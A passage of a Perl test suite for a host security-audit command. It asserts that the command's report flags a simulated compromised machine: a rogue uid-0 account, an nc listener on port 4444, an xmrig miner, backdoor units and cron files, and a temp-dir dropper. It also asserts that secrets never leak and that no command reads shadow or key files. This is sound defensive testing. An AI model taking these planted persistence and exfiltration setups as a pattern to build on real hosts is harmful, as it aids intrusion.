is_deeply $doc->{missing}, [], 'as root nothing is missing' or diag explain $doc->{missing};

# ---- the secrets: none of them anywhere in the document ----------------------------------------------------------------
for my $k (sort keys %SECRET) {
    my $needle = $SECRET{$k} =~ s/\s+\z//r;
    for my $piece (grep { length > 8 } split /\n/, $needle) { unlike $json, qr/\Q$piece\E/, "the document never carries the planted $k" }
}
unlike $json, qr/PLANTED/, 'no planted marker of any kind';
unlike $json, qr/\$6\$|\$y\$/, 'no password hash shape';
unlike $json, qr/PRIVATE KEY/, 'no key body';
ok !(grep { $_->[0] eq 'hearth' || "@$_" =~ /\bexport\b/ || $_->[0] =~ /^(?:cat|head|tail|less|sh|bash)$/ && "@$_" =~ /secrets|shadow|\.key/ } @cmds), 'hearth export never runs, no file of secrets is read by a command';

# ---- os -------------------------------------------------------------------------------------------------------------
my $os = $doc->{sections}{os};
is $os->{release}{name}, 'Ubuntu 26.04 LTS'; is $os->{release}{version}, '26.04'; is $os->{kernel}, '7.0.0-48-generic'; is $os->{uptime_seconds}, 1234567; is $os->{boot_id}, '0f8a1b2c-0000-4000-8000-000000000001';
ok $os->{reboot_required}{required}, 'reboot required'; is_deeply $os->{reboot_required}{packages}, [ 'linux-image-7.0.0-48-generic', 'linux-base' ], 'the packages, once each';
is $os->{unattended_upgrades}{last_run_age_seconds}, 3 * 86400, 'unattended-upgrades last ran 3 days ago'; ok $os->{unattended_upgrades}{installed};

# ---- packages ----------------------------------------------------------------------------------------------------------
my $pk = $doc->{sections}{packages};
is $pk->{count}, 8, 'installed count (the half-configured one apart)'; like $pk->{set_sha256}, qr/^[0-9a-f]{64}$/, 'the set hashed'; is $pk->{hearthd}, '0.107.1';
is_deeply $pk->{not_fully_installed}, [ { name => 'broken', status => 'half-configured' } ], 'a half-configured package'; is_deeply $pk->{held}, ['heldpkg'];
is $pk->{security_updates}{count}, 1, 'security updates waiting (Hearth::Node: the -security pocket alone)'; is_deeply $pk->{security_updates}{packages}, [qw(openssh-server)];
is_deeply $pk->{origins}{foreign}, [ { name => 'localpkg', version => '1.0' } ], 'the package no apt source offers'; is $pk->{origins}{checked_packages}, 8; is scalar @{ $pk->{origins}{sources} }, 2, 'the sources'; ok !$pk->{origins}{cached}, 'first run: not from the cache';
is_deeply $main::verify_set, [qw(hearthd libpam-modules nginx openssh-server postgresql redis-server sudo)], 'dpkg -V: the security set that is installed, libpam-*, the enabled features\' packages' or diag explain $main::verify_set;
is_deeply $pk->{verify}{changed}, [ { path => '/etc/ssh/sshd_config', flags => '??5??????', conffile => JSON::PP::true, why => undef }, { path => '/usr/bin/sudo', flags => '??5??????', conffile => JSON::PP::false, why => undef },
                                    { path => '/etc/nftables.conf', flags => '??5??????', conffile => JSON::PP::true, why => 'written by the firewall feature' },
                                    { path => '/usr/lib/systemd/system/container-getty@.service', flags => '??5??????', conffile => JSON::PP::false, why => 'rewritten by the container host when the container starts' } ], 'the changed files, conffile or not, with a reason where Hearth or the host wrote them' or diag explain $pk->{verify}{changed};
is_deeply [ map { $_->{path} } @{ $pk->{verify}{unexplained} } ], [ '/etc/ssh/sshd_config', '/usr/bin/sudo' ], 'the unexplained ones'; is $pk->{verify}{unexplained_count}, 2;
is_deeply $pk->{verify}{missing_files}, [ { path => '/usr/share/doc/sudo/README', conffile => JSON::PP::false } ]; is $pk->{verify}{changed_count}, 4;

# ---- users --------------------------------------------------------------------------------------------------------------
my $us = $doc->{sections}{users};
is $us->{count}, 7; is_deeply [ map { $_->{name} } @{ $us->{with_shell} } ], [qw(root gardner mallory evil nopw)], 'the accounts with a shell';
is_deeply $us->{uid0}, [qw(root evil)], 'two uid 0 accounts';
is_deeply $us->{password_set}, [qw(root gardner mallory)], 'who has a password'; is_deeply $us->{password_empty}, ['nopw'], 'an empty password field'; is $us->{password_locked_count}, 2;
is_deeply $us->{sudo_members}, { sudo => [qw(gardner mallory)], admin => [] }, 'the sudo groups\' members (wheel does not exist here)';
is scalar @{ $us->{sudoers} }, 2; is $us->{sudoers}[0]{path}, '/etc/sudoers'; is $us->{sudoers}[0]{mode}, '0440'; like $us->{sudoers}[0]{sha256}, qr/^[0-9a-f]{64}$/; is $us->{sudoers}[0]{lines}, 4; ok !exists $us->{sudoers}[0]{content};
my %ak = map { $_->{user} => $_ } @{ $us->{authorized_keys} };
is_deeply [ sort keys %ak ], [qw(gardner mallory root)], 'every authorized_keys file found (root\'s too)';
is $ak{mallory}{mode}, '0644', 'the file mode'; is $ak{mallory}{path}, '/home/mallory/.ssh/authorized_keys';
is_deeply $ak{mallory}{keys}, [ { bits => 256, fingerprint => 'SHA256:MalloryFP', comment => 'mallory@evil', type => 'ED25519' }, { bits => 3072, fingerprint => 'SHA256:MalloryRSA', comment => '', type => 'RSA' } ], 'keys as fingerprints';
is $us->{key_count}, 4; is $us->{sshd}{permitrootlogin}, 'prohibit-password'; is $us->{sshd}{passwordauthentication}, 'no'; like $us->{sshd_config}{sha256}, qr/^[0-9a-f]{64}$/;

# ---- persistence --------------------------------------------------------------------------------------------------------
my $pe = $doc->{sections}{persistence};
my %fu = map { $_->{path} => $_ } @{ $pe->{units}{foreign} };
is_deeply [ sort keys %fu ], [ '/etc/systemd/system/sshd.service.d/override.conf', '/etc/systemd/system/totally-fine.service', '/etc/systemd/system/totally-fine.timer' ], 'the foreign units and drop-ins: not a package\'s, not Hearth\'s' or diag explain [ sort keys %fu ];
is $pe->{units}{foreign_count}, 3; is $pe->{units}{hearth}, 3, 'Hearth\'s drop-ins (hearth.conf, hearth-metrics.conf, the monitor\'s interval.conf) are Hearth\'s'; is $pe->{units}{owned}, 3, 'ssh.service counts as owned though dpkg knows it as /lib/...: the merged-usr alias was asked'; is $pe->{units}{files}, 9;
is_deeply $fu{'/etc/systemd/system/totally-fine.timer'}{enabled_by}, ['/etc/systemd/system/multi-user.target.wants/totally-fine.timer'], 'the wants link that enables it';
is $fu{'/etc/systemd/system/totally-fine.timer'}{unit_state}, 'enabled'; like $fu{'/etc/systemd/system/totally-fine.timer'}{active}, qr/^active/; like $fu{'/etc/systemd/system/totally-fine.service'}{sha256}, qr/^[0-9a-f]{64}$/;
is_deeply $pe->{transient}, { count => 2, hearth => 1, other => ['miner.service'] }, 'transient units: Hearth\'s and the other';
is_deeply $pe->{timers}{active}, [qw(apt-daily.timer totally-fine.timer)];
is_deeply $pe->{cron}{foreign}, ['/etc/cron.d/evil'], 'the cron file no package owns'; is $pe->{cron}{files}[0]{package}, 'cron'; is scalar @{ $pe->{cron}{user_crontabs} }, 1; is $pe->{cron}{user_crontabs}[0]{user}, 'mallory'; is $pe->{cron}{user_crontabs}[0]{lines}, 1;
is $pe->{at_jobs}, 1; ok $pe->{rc_local}{present}; ok $pe->{rc_local}{executable}; is $pe->{rc_local}{lines}, 3; ok !$pe->{ld_so_preload}{present};
is_deeply [ map { $_->{path} } @{ $pe->{profile_d}{foreign} } ], ['/etc/profile.d/z-planted.sh']; is $pe->{kernel_modules}{count}, 2; like $pe->{kernel_modules}{set_sha256}, qr/^[0-9a-f]{64}$/;

# ---- network: expected and unexpected listeners, outbound outside the suite, nft -----------------------------------------------
my $ne = $doc->{sections}{network};
my %by = map { "$_->{port}/$_->{proto}/" . ($_->{address} // '') => $_ } @{ $ne->{listening} };
is scalar @{ $ne->{listening} }, 14, 'every socket';
ok $by{'22/tcp/0.0.0.0'}{expected}, '22: ssh'; is $by{'22/tcp/0.0.0.0'}{why}, 'ssh'; is $by{'22/tcp/0.0.0.0'}{package}, 'openssh-server'; is $by{'22/tcp/0.0.0.0'}{exe}, '/usr/sbin/sshd';
ok $by{'443/tcp/0.0.0.0'}{expected}; is $by{'443/tcp/0.0.0.0'}{why}, 'firewall: web'; is $by{'443/tcp/0.0.0.0'}{process}, 'nginx'; is $by{'443/tcp/0.0.0.0'}{pid}, 200;
ok $by{'8081/tcp/127.0.0.1'}{expected}; is $by{'8081/tcp/127.0.0.1'}{why}, 'manifest: login', 'a manifest port';
ok $by{'8087/tcp/127.0.0.1'}{expected}, 'the api daemon\'s listen URL';
ok $by{'5432/tcp/127.0.0.1'}{expected}; is $by{'5432/tcp/127.0.0.1'}{why}, 'manifest: db';
ok $by{'6379/tcp/127.0.0.1'}{expected}, 'redis on the loopback'; is $by{'6379/tcp/127.0.0.1'}{why}, 'loopback daemon of redis-server', '... a package of an enabled feature';
ok $by{'53/udp/127.0.0.53%lo'}{expected}; is $by{'53/udp/127.0.0.53%lo'}{why}, 'base system';
ok $by{'6050/tcp/10.11.0.52'}{expected}; is $by{'6050/tcp/10.11.0.52'}{why}, 'firewall: open', 'a port in an open range';
ok $by{'5232/tcp/127.0.0.1'}{expected}, 'radicale on the loopback, under python'; is $by{'5232/tcp/127.0.0.1'}{why}, 'unit of calendar: radicale.service', '... its unit is the calendar feature\'s'; is $by{'5232/tcp/127.0.0.1'}{unit}, 'radicale.service';
ok $by{'9113/tcp/*'}{expected}, 'the nginx exporter'; is $by{'9113/tcp/*'}{why}, 'metrics: web (nginx)', '... a metrics job of the manifest';
is $by{'9113/tcp/*'}{process}, 'prometheus-ngin', 'the daemon owns the socket, not the child that inherited it'; is $by{'9113/tcp/*'}{pid}, 1100;
ok !$by{'7777/tcp/127.0.0.1'}{expected}, 'another python on the loopback, in a unit of nobody\'s: unexpected'; is $by{'7777/tcp/127.0.0.1'}{unit}, 'backdoor.service';
ok !$by{'4444/tcp/0.0.0.0'}{expected}, '4444: unexpected'; is $by{'4444/tcp/0.0.0.0'}{process}, 'nc'; is $by{'4444/tcp/0.0.0.0'}{package}, 'netcat-openbsd'; ok !defined $by{'4444/tcp/0.0.0.0'}{why};
ok !$by{'9999/tcp/0.0.0.0'}{expected}, '9999: unexpected'; ok !defined $by{'9999/tcp/0.0.0.0'}{package}, '... its binary is no package\'s'; is $by{'9999/tcp/0.0.0.0'}{exe}, '/opt/miner/xmrig';
is_deeply [ map { $_->{port} } @{ $ne->{unexpected} } ], [ 4444, 7777, 9999 ], 'the unexpected list';
is $ne->{outbound}{connections}, 12; is $ne->{outbound}{inbound}, 3, 'the ssh session, the metrics node scraping the exporter (an IPv4-mapped peer), a client of nginx: arrived at a listening port, inbound';
is $ne->{outbound}{inside}, 6, 'loopback, the fleet node (once as ::ffff:10.11.0.53), the database host, what login.<bd> resolves to, the dns public_ip: inside';
{ my %in = $sec->inside_addresses; ok $in{'203.0.113.10'}, 'what <bd> and login.<bd> resolve to is inside (the injected resolver)'; ok $in{'203.0.113.11'}, 'the dns feature\'s public_ip is inside, enabled or not'; ok !$in{'1.1.1.1'}; }
is_deeply $ne->{outbound}{outside}, [ { peer => '1.1.1.1', port => 443, process => 'nc', pid => 401, count => 2 }, { peer => '203.0.113.9', port => 4444, process => 'xmrig', pid => 800, count => 1 } ], 'outbound outside the suite, aggregated';
like $ne->{nft}{ruleset_sha256}, qr/^[0-9a-f]{64}$/;
is Hearth::Security::_nft_structure("set s {\n\telements = { 1.1.1.1, 2.2.2.2 }\n}\nip saddr \@s counter packets 1 bytes 2 drop\n"), Hearth::Security::_nft_structure("set s {\n\telements = { 3.3.3.3 }\n}\nip saddr \@s counter packets 999 bytes 9 drop\n"), 'the hash is of the structure: set elements and counters left out';
isnt Hearth::Security::_nft_structure("tcp dport 22 accept\n"), Hearth::Security::_nft_structure("tcp dport 23 accept\n"), '... a changed rule still changes it'; is_deeply $ne->{nft}{tables}, [ 'inet badips', 'ip evil' ]; is_deeply $ne->{nft}{foreign_tables}, ['ip evil'], 'a table Hearth did not write';
ok !$ne->{nft}{firewall_feature}, 'the firewall feature is off here'; like $ne->{nft}{note}, qr/a firewall Hearth did not write/, '... so the foreign-ruleset note';
is $ne->{hosts}{lines}, 2; is_deeply $ne->{resolv}{nameservers}, [qw(1.1.1.1 8.8.8.8)]; is_deeply $ne->{resolv}{search}, ['home.test']; is scalar @{ $ne->{routes} }, 3;
is_deeply $ne->{interfaces}, [ { iface => 'eth0', address => '10.20.3.52', prefix => 22 }, { iface => 'eth1', address => '10.11.0.52', prefix => 24 } ];

# ---- files ---------------------------------------------------------------------------------------------------------------
my $fi = $doc->{sections}{files};
is $fi->{setuid}{count}, 3; is_deeply [ map { $_->{path} } @{ $fi->{setuid}{unowned} } ], ['/usr/local/bin/shx'], 'the setuid binary no package owns';
ok((grep { "@$_" =~ /^find \S+ -xdev \( -type d -name lost\+found -prune \) -o -type f \( -perm -4000/ } @cmds), 'the setuid find prunes lost+found (the host\'s root owns it on an unprivileged container)');
ok((grep { "@$_" =~ m{^find \S+/etc -xdev \( -path \S+/etc/hearth/tls -prune \) -o -type f -newer } } @cmds), 'the /etc changes find leaves /etc/hearth/tls out (certificates renew there by timer)');
like $fi->{setuid}{unowned}[0]{sha256}, qr/^[0-9a-f]{64}$/, '... hashed'; is $fi->{setuid}{unowned}[0]{mode}, '4755'; is $fi->{setuid}{entries}[0]{package}, 'sudo';
is_deeply $fi->{world_writable}{entries}, [ { path => '/etc/motd', mode => '666', owner => 'root', type => 'file' }, { path => '/srv/drop', mode => '777', owner => 'mallory', type => 'directory' } ];
is $fi->{hearth_etc}{count}, 6; is_deeply $fi->{hearth_etc}{loose_modes}, ['secrets/loose.password'], 'a secret readable by others';
my ($ls) = grep { $_->{path} eq 'secrets/login.secret' } @{ $fi->{hearth_etc}{entries} }; is $ls->{mode}, '600', 'names and modes under /etc/hearth'; ok !exists $ls->{sha256} && !exists $ls->{content}, '... and nothing else of a secret';
is_deeply $fi->{temp_executables}, [ { path => '/tmp/dropper', mode => '755', owner => 'mallory', size => 10 } ];
is $fi->{etc_changed_since_apply}{count}, 1; is_deeply $fi->{etc_changed_since_apply}{paths}, ['/etc/newer.conf']; like $fi->{etc_changed_since_apply}{since}, qr/^2027-/;

# ---- access --------------------------------------------------------------------------------------------------------------
my $ac = $doc->{sections}{access};
is $main::journal_n, 20000, 'the journal is read bounded';
is $ac->{ssh}{failed}{total}, 2; is_deeply $ac->{ssh}{failed}{by_source}, { '203.0.113.7' => 2 }; is_deeply $ac->{ssh}{invalid_users}, { admin => 1 };
is $ac->{ssh}{accepted}{total}, 3; is_deeply $ac->{ssh}{accepted}{sessions}, [ { user => 'gardner', source => '10.20.0.5', method => 'publickey', key_type => 'ED25519', fingerprint => 'SHA256:GardnerFP', count => 2 }, { user => 'mallory', source => '203.0.113.9', method => 'publickey', key_type => 'ED25519', fingerprint => 'SHA256:MalloryFP', count => 1 } ], 'accepted sessions by user, source and key';
is_deeply $ac->{ssh}{preauth_closed_by_source}, { '198.51.100.4' => 1 };
is_deeply $ac->{sudo}{by_user}, { gardner => { count => 2, as => { root => 2 } }, mallory => { count => 1, as => { root => 1 } } }; is_deeply $ac->{sudo}{commands}, { '/usr/bin/hearth' => 2, '/usr/bin/bash' => 1 }, 'the binaries, never the arguments'; is $ac->{sudo}{failures}, 1;
unlike $json, qr/PLANTEDSUDOARG/, 'a sudo command line\'s arguments are not in the document';
is $ac->{fleet}{asks}{'hearth-sb53 from 10.11.0.53'}{total}, 3; is_deeply $ac->{fleet}{asks}{'hearth-sb53 from 10.11.0.53'}{paths}, { 'GET /status' => 2, 'GET /security' => 1 };
is_deeply $ac->{fleet}{refused}, [ { from => '203.0.113.11', what => 'GET /status', why => 'unknown key', count => 2 } ]; is_deeply $ac->{fleet}{masters_seen}, [ { label => 'hearth-sb53', from => '10.11.0.53', at => Hearth::Security::iso($T0 - 30) } ];
is $ac->{mcp}{calls}, 2; is_deeply $ac->{mcp}{tools}, { hearth_status => 1, account_list => 1 }; is $ac->{mcp}{errors}, 1;
is $ac->{daemons}{signin_failed}{total}, 2; is_deeply $ac->{daemons}{signin_failed}{by_source}, { '203.0.113.7' => 2 }; is $ac->{daemons}{signin_throttled}{total}, 1; is $ac->{daemons}{token_refused}{total}, 1;
is $ac->{daemons}{second_factor_wrong}{total}, 1; is $ac->{daemons}{webdav_failed}{total}, 1, 'the webdav line is webdav\'s, not a plain failed sign-in'; is $ac->{daemons}{accounts_targeted}, 1;
is_deeply $ac->{last}, { available => JSON::PP::false, why => 'last(1) is not installed' }, 'no last(1) on this box: said, not failed';

# ---- app: identity through the store; nothing for the features that are off -------------------------------------------------------
my $ap = $doc->{sections}{app};
is_deeply [ sort grep { !/^(?:at|ms)$/ } keys %$ap ], [qw(identity web)], 'app: identity and web (the others are off)';
is_deeply $ap->{web}{sites}, [ { site => 'login', default_server => JSON::PP::false, requests => 4, status_4xx => 2, status_5xx => 1, by_status => { 404 => 2, 200 => 1, 502 => 1 }, top_clients => { '203.0.113.7' => 2, '10.20.0.5' => 2 } },
                               { site => 'www', default_server => JSON::PP::true, requests => 1, status_4xx => 0, status_5xx => 0, by_status => { 200 => 1 }, top_clients => { '203.0.113.7' => 1 } } ], 'web: per site, counts only (a site without a log is left out)';
is_deeply $ap->{identity}{accounts}, { active => 3, disabled => 0, archived => 0, deleted => 1 };
is_deeply $ap->{identity}{audit_24h}, { 'login.ok' => 12, 'login.failed' => 3, 'token.created' => 1 }; is_deeply $fake_store->{calls}[-1], [ 'audit_event_counts', since => $T0 - 86400 ], 'the audit counted since a day ago';
is_deeply [ map { $_->{email} } @{ $ap->{identity}{admins} } ], [qw(ann@home.test bob@home.test)], 'the admins (a deleted one is no admin)';
is $ap->{identity}{admins}[0]{second_factor}, 'totp'; ok !defined $ap->{identity}{admins}[1]{second_factor}; is $ap->{identity}{admins_without_second_factor}, 1; is $ap->{identity}{admin_count}, 2;
is_deeply $ap->{identity}{roles}, { admin => 2, user => 1 }; is_deeply $ap->{identity}{tokens}, { personal => 2, access => 1, refresh => 1 };
is $ap->{identity}{oauth}{apps}[0]{client_id}, 'app_abc'; is $ap->{identity}{oauth}{suite}[0]{client_id}, 'hearth-webmail'; ok $ap->{identity}{admin_second_factor_required};

# ---- the counts that matter, and the text forms -------------------------------------------------------------------------------
my $c = Hearth::Security::counts($doc);
is_deeply [ @$c{qw(unexpected_listeners outbound_outside foreign_units foreign_cron unowned_setuid world_writable loose_modes temp_executables keys password_empty security_updates foreign_packages verify_changed reboot_required ssh_failed ssh_accepted signin_failed token_refused fleet_refused nft_foreign_tables admins_without_second_factor missing)} ],
          [ 3, 2, 3, 1, 1, 2, 1, 1, 4, 1, 1, 1, 2, 1, 2, 3, 2, 1, 1, 1, 1, 0 ], 'the counts' or diag explain $c;
is_deeply $c->{uid0}, [qw(root evil)];
like Hearth::Security::counts_line($c), qr/^listeners unexpected 3 · outbound outside 2 · foreign units 3 · foreign cron 1 · unowned setuid 1 · world-writable 2 · uid0 2 \(root,evil\) · keys 4 · changed by dpkg -V 2 · foreign packages 1 · updates waiting 1 · ssh failed 2 · sign-ins failed 2 · tokens refused 1 · asks refused 1 · missing 0$/, 'one line of counts';
my @lines = $sec->text_lines($doc);
like $lines[0], qr/^hearth security facts -- sb52\.home\.test, hearthd \Q$Hearth::VERSION\E, 2027-01-15T\d\d:\d\d:\d\dZ, \d+ ms$/, 'the headline';
like "@lines", qr/os\s+Ubuntu 26\.04 LTS, kernel 7\.0\.0-48-generic, up 14 d, REBOOT REQUIRED, security updates ran 3 d ago/, 'the os line';
like "@lines", qr/packages\s+8 installed, 1 held, 1 security updates waiting, 1 from no apt source, dpkg -V: 2 unexplained of 4 changed files in 7 packages/, 'the packages line';
like "@lines", qr/users\s+7 accounts, 5 with a shell, uid 0: root evil, sudo: gardner mallory, 3 authorized_keys files, 4 keys, password set: 3, EMPTY PASSWORD: 1/, 'the users line';
like "@lines", qr/persistence\s+9 unit files, 3 foreign, 2 cron files, 1 foreign, 1 user crontabs, rc\.local PRESENT, ld\.so\.preload absent, 2 kernel modules/, 'the persistence line';
like "@lines", qr/network\s+14 listening, 3 unexpected, 2 outbound outside the suite, nft: 2 tables, 1 foreign/, 'the network line';
like "@lines", qr/files\s+3 setuid\/setgid, 1 unowned, 2 world-writable, \/etc\/hearth: 6 entries, 1 loose, 1 executables in temp dirs, 1 files in \/etc changed since the last apply/, 'the files line';
like "@lines", qr/access\s+ssh: 2 failed, 3 accepted, 1 invalid users, sudo: gardner 2 mallory 1, 1 failures, fleet: 1 askers, 1 refused, login\/api: 2 failed sign-ins, 1 tokens refused/, 'the access line';
like "@lines", qr/app\s+identity: 3 active accounts, 2 admins \(1 without a second factor\), web: 2 sites, 3 4xx\/5xx/, 'the app line';
unlike "@lines", qr/PLANTED/, 'the text form carries no secret either';

# ---- the cache: the slow parts kept 20 h (0600), --fresh ignores it, an old one is renewed ------------------------------------------
ok -f "$d/state/security-cache.json", 'the cache file is written'; is sprintf('%04o', (stat "$d/state/security-cache.json")[2] & 07777), '0600', '... root only';
is_deeply $doc->{cache}{used}, [], 'first run: nothing came from the cache'; ok $doc->{cache}{written};
my $runs_before = $verify_runs;
my $finds = sub { scalar grep { $_->[0] eq 'find' && "@$_" =~ /-perm -4000|-perm -0002/ } @cmds };
my $f0 = $finds->();
$now += 3600; @cmds = ();
my $doc2 = sec_for()->facts;
is $verify_runs, $runs_before, 'an hour later dpkg -V does not run again'; is $finds->(), 0, '... nor the two finds';
is_deeply $doc2->{cache}{used}, [qw(origins setuid verify world_writable)], 'the four slow parts came from the cache';
ok $doc2->{sections}{packages}{verify}{cached}, 'verify says it is cached'; is $doc2->{sections}{packages}{verify}{age_seconds}, 3600; is_deeply $doc2->{sections}{packages}{verify}{changed}, $pk->{verify}{changed}, '... the same answer';
is_deeply $doc2->{sections}{files}{setuid}{unowned}, $fi->{setuid}{unowned}, 'the setuid list too';
@cmds = ();
my $doc3 = sec_for()->facts(fresh => 1);
is $verify_runs, $runs_before + 1, '--fresh runs dpkg -V again'; is $finds->(), 2, '... and the finds'; is_deeply $doc3->{cache}{used}, [], 'nothing from the cache';
$now += 21 * 3600; @cmds = ();
my $doc4 = sec_for()->facts;
is $verify_runs, $runs_before + 2, '21 hours later the cache is stale: run again'; is_deeply $doc4->{cache}{used}, [];
$now += 60; @cmds = ();
is_deeply sec_for()->facts->{cache}{used}, [qw(origins setuid verify world_writable)], 'and kept again';
# a section subset
my $sub = sec_for()->facts(sections => [qw(os users)]);
is_deeply [ sort keys %{ $sub->{sections} } ], [qw(os users)], '--section: those alone';
eval { sec_for()->facts(sections => ['nonsense']) }; like $@, qr/^usage: .*unknown section 'nonsense'/, 'an unknown section is a usage error';

# ---- not root: what goes missing, and the document still stands ------------------------------------------------------------------
{
    chmod 0000, "$R/etc/shadow";
    $now += 60; @cmds = (); @unknown = ();
    my $u = sec_for(euid => 1000)->facts(fresh => 1);
    ok !$u->{root}, 'not root';
    my %m = map { $_->{section} => $_->{why} } @{ $u->{missing} };
    like $m{'users.shadow'}, qr/needs root/, 'the shadow file is missing, said so'; like $m{'packages.security_updates'}, qr/needs root/; like $m{'network.nft'}, qr/needs root/; like $m{'app.identity'}, qr/needs root/;
    ok !exists $u->{sections}{users}{password_set}, 'no password facts'; ok !exists $u->{sections}{network}{nft}{ruleset_sha256}, 'no ruleset hash'; ok !exists $u->{sections}{app}{identity}, 'no identity facts';
    ok !exists $u->{sections}{users}{sshd}, 'sshd -T is not tried';
    is_deeply $u->{sections}{users}{uid0}, [qw(root evil)], 'what a plain user can read is still there';
    is scalar @{ $u->{sections}{network}{listening} }, 14;
    like join("\n", sec_for(euid => 1000)->text_lines($u)), qr/NOT ROOT: much is missing/, 'the text says so'; like join("\n", sec_for(euid => 1000)->text_lines($u)), qr/^missing\s+/m, '... and lists what';
    chmod 0600, "$R/etc/shadow";
}

# ---- the verb through the CLI: hearth security facts [--json] [--section] [--fresh], help, usage --------------------------------------
{
    no warnings 'redefine';
    my $orig = \&Hearth::Security::new;
    local *Hearth::Security::new = sub ($class, %o) { my $cli = $o{cli}; $cli->{node} = Hearth::Node->new(runner => $runner, proc => "$d/proc", root => $R, security_updates_file => "$d/state/security-updates.json", euid => 0);
                                                     require Hearth::Identity; $cli->{module}{identity} = Hearth::Identity->new(cli => $cli, name => 'identity', command => 'account', config => $cli->config, fcfg => { enabled => 1 }, store => $fake_store);
                                                     return $orig->($class, %o, runner => $runner, root => $R, proc => "$d/proc", now => sub { $now }, euid => 0, cache_file => "$d/state/security-cache.json", firewall => $fw, hostname => 'sb52') };
    sub run (@argv) { my ($o, $e) = ('', ''); open my $oh, '>', \$o; open my $eh, '>', \$e; my $rc; { local *STDOUT = $oh; local *STDERR = $eh; $rc = Hearth::CLI->run(@argv) } close $oh; close $eh; return ($rc, $o, $e) }
    my ($rc, $o, $e) = run('security', 'facts');
    is $rc, 0, 'hearth security facts' or diag $e; like $o, qr/^hearth security facts -- sb52\.home\.test/, 'the text form'; like $o, qr/^SECTION\s+FACTS$/m, 'a table';
    ($rc, $o, $e) = run('security', 'facts', '--json');
    is $rc, 0; my $j = JSON::PP->new->decode($o); is $j->{hostname}, 'sb52', '--json after the verb'; is_deeply [ sort keys %{ $j->{sections} } ], [qw(access app files network os packages persistence users)];
    ($rc, $o, $e) = run('--json', 'security', 'facts', '--section', 'os,network', '--fresh');
    is $rc, 0; $j = JSON::PP->new->decode($o); is_deeply [ sort keys %{ $j->{sections} } ], [qw(network os)], '--json before, --section and --fresh after';
    ($rc, $o, $e) = run('security');
    is $rc, 0, 'security alone is facts'; like $o, qr/^hearth security facts/;
    ($rc, $o, $e) = run('security', 'help');
    is $rc, 0; like $o, qr/^usage: hearth security <verb>/m; like $o, qr/facts \[--json\] \[--section <a,b>\] \[--fresh\]/, 'help lists the verb';
    ($rc, $o, $e) = run('security', 'nonsense');
    is $rc, 2, 'an unknown verb is a usage error'; like $e, qr/^usage: hearth security facts/;
    ($rc, $o, $e) = run('security', 'facts', '--section', 'nope');
    is $rc, 2; like $e, qr/unknown section 'nope'/;
    ($rc, $o, $e) = run('security', 'facts', '--bogus');
    is $rc, 2, 'an unknown option is a usage error';
    ($rc, $o, $e) = run('help');
    like $o, qr/^  security facts \[--json\] \[--section <a,b>\] \[--fresh\]/m, 'hearth help lists it'; like $o, qr/^  fleet security \[--json\] \[<node>\.\.\.\]/m, '... and the fleet verb';
}

done_testing;
